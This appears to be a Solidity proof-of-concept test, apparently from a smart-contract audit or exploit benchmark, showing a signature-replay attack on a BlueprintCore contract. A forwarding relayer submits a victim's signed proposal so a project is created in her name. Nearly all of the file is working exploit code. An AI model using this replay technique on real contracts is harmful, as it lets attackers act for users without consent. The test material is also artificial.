// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Relayer_562_L11_r1 {
    function forward(address target, bytes calldata data) external returns (bytes memory) {
        (bool ok, bytes memory ret) = target.call(data);
        if (!ok) {
            assembly {
                revert(add(ret, 32), mload(ret))
            }
        }
        return ret;
    }
}

contract Exploit_562_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address alice = vm.addr(pk);
        bytes32 pid = keccak256("relayer-replay-project");
        string memory recParam = "base64RecParam";
        string memory serverURL = "serverURL";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, recParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        Relayer_562_L11_r1 relayer = new Relayer_562_L11_r1();
        _attacker(address(relayer));

        bytes memory inner = abi.encodeWithSelector(
            BlueprintCore.createProjectIDAndProposalRequestWithSig.selector,
            pid, recParam, serverURL, sig
        );
        bytes memory outer = abi.encodeWithSelector(
            Relayer_562_L11_r1.forward.selector,
            address(blueprint), inner
        );

        bool ok = _bypass("relayerReplay", address(relayer), outer);
        assertTrue(ok, "bypass failed");
        assertEq(blueprint.getLatestUserProjectID(alice), pid, "project not created for Alice");
    }
}
